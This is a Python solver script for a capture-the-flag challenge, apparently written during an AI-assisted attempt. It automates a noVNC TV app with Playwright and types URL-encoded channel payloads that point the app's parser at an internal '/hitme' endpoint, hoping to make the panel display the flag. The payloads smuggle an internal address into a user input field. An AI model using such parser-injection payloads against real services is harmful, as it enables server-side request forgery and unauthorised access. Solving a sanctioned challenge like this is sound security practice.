#!/usr/bin/env python3
import json
import re
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

from playwright.sync_api import sync_playwright


CHAL = Path("/Users/jeromequeck/CTF/competitions/nhnc-2026/challenges/legendyang/watch-tv")
ATTEMPT = CHAL / "solve" / "attempt-codex-05"
OUT = ATTEMPT / "live_tool_fingerprint_probe"
BASE = "http://tpe.chal2.teagod.tech:8000/"
TOKEN_PATH = CHAL.parents[2] / ".token"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def fetch(url, cookie="", headers=None, limit=60000):
    h = {}
    if cookie:
        h["Cookie"] = cookie
    if headers:
        h.update(headers)
    req = urllib.request.Request(url, headers=h)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return {"status": r.status, "headers": dict(r.headers), "body": r.read(limit).decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "headers": dict(e.headers), "body": e.read(limit).decode("utf-8", "replace")}
    except Exception as e:
        return {"error": repr(e), "body": ""}


def create_instance():
    token = TOKEN_PATH.read_text(encoding="utf-8").strip()
    opener = urllib.request.build_opener(NoRedirect)
    data = urllib.parse.urlencode({"token": token, "captcha": ""}).encode()
    req = urllib.request.Request(urllib.parse.urljoin(BASE, "create"), data=data)
    try:
        with opener.open(req, timeout=20) as r:
            result = {"status": r.status, "headers": dict(r.headers), "body": r.read(4000).decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        result = {"status": e.code, "headers": dict(e.headers), "body": e.read(4000).decode("utf-8", "replace")}
    cookie = result.get("headers", {}).get("Set-Cookie", "").split(";", 1)[0]
    safe = json.loads(json.dumps(result).replace(token, "[REDACTED_TOKEN]"))
    return cookie, safe


def discover(cookie):
    root = fetch(BASE, cookie)
    urls = sorted(set(re.findall(r"http://[a-zA-Z0-9.-]+\.chal2\.teagod\.tech:\d+/?[^\s\"'<>]*", root.get("body", ""))))
    probes = []
    tv = panel = None
    for u in urls:
        base = u.rstrip("/")
        page = fetch(base + "/", cookie)
        vnc = fetch(base + "/vnc.html", cookie)
        hitme = fetch(base + "/hitme", cookie)
        probes.append({
            "url": base,
            "root_status": page.get("status"),
            "vnc_status": vnc.get("status"),
            "hitme_status": hitme.get("status", hitme.get("error")),
            "prefix": page.get("body", "")[:300],
        })
        if "Directory listing" in page.get("body", "") and "noVNC" in vnc.get("body", ""):
            tv = base
        if "chal-panel" in page.get("body", "") or hitme.get("status") == 200:
            panel = base
    if (not tv or not panel) and len(urls) == 2:
        tv, panel = sorted(u.rstrip("/") for u in urls)
    if not tv or not panel:
        raise RuntimeError(f"could not identify tv/panel from urls={urls}")
    return tv, panel, probes


def panel_flags(panel):
    body = fetch(panel + "/").get("body", "")
    return re.findall(r"NHNC\{[^}]+\}", body), body[:900]


def screenshot_canvas(page, name):
    canvas = page.query_selector("canvas")
    if canvas:
        path = OUT / f"{name}.png"
        canvas.screenshot(path=str(path))
        return str(path)
    return ""


def enter_channel(page, text):
    # QML: Channels row is left sidebar around y=437 in previous calibrated probes.
    page.mouse.click(55, 437)
    page.wait_for_timeout(1500)
    page.mouse.click(320, 205)
    page.keyboard.press("Meta+A")
    page.keyboard.press("Control+A")
    page.keyboard.type(text, delay=5)
    page.keyboard.press("Enter")
    page.wait_for_timeout(10000)


def main():
    OUT.mkdir(exist_ok=True)
    cookie, create_report = create_instance()
    tv, panel, probes = discover(cookie)
    vnc = f"{tv}/vnc.html?autoconnect=1&resize=scale&password="
    results = []
    channel_payloads = [
        # Tool-fingerprint parser forms from WWW::PipeViewer::RegularExpressions.
        "http://example.invalid/channel/chal%3A8080%2Fhitme",
        "http://example.invalid/c/chal%3A8080%2Fhitme",
        "@chal%3A8080%2Fhitme",
        "chal%3A8080%2Fhitme",
    ]

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True, executable_path="/Applications/Google Chrome.app/Contents/MacOS/Google Chrome")
        page = browser.new_page(viewport={"width": 1280, "height": 900})
        page.goto(vnc, wait_until="domcontentloaded", timeout=30000)
        page.wait_for_timeout(12000)

        for key in ["f", "F", "Alt+F", "Control+F"]:
            page.keyboard.press(key)
            page.wait_for_timeout(4000)
            flags, prefix = panel_flags(panel)
            results.append({"kind": "hidden_key", "key": key, "flags": flags, "panel_prefix": prefix, "screenshot": screenshot_canvas(page, f"key_{key.replace('+', '_')}")})
            if flags:
                break

        if not any(r["flags"] for r in results):
            for payload in channel_payloads:
                enter_channel(page, payload)
                flags, prefix = panel_flags(panel)
                results.append({"kind": "channel_parser_payload", "payload": payload, "flags": flags, "panel_prefix": prefix, "screenshot": screenshot_canvas(page, "channel_" + re.sub(r"[^A-Za-z0-9]+", "_", payload)[:80])})
                if flags:
                    break
        browser.close()

    report = {
        "create": create_report,
        "tv_url": tv,
        "panel_url": panel,
        "discovery": probes,
        "results": results,
    }
    (OUT / "report.json").write_text(json.dumps(report, indent=2), encoding="utf-8")
    for r in results:
        print(json.dumps({k: r[k] for k in r if k not in {"panel_prefix"}}, ensure_ascii=False))
    print(f"WROTE {OUT.relative_to(CHAL)}")


if __name__ == "__main__":
    main()
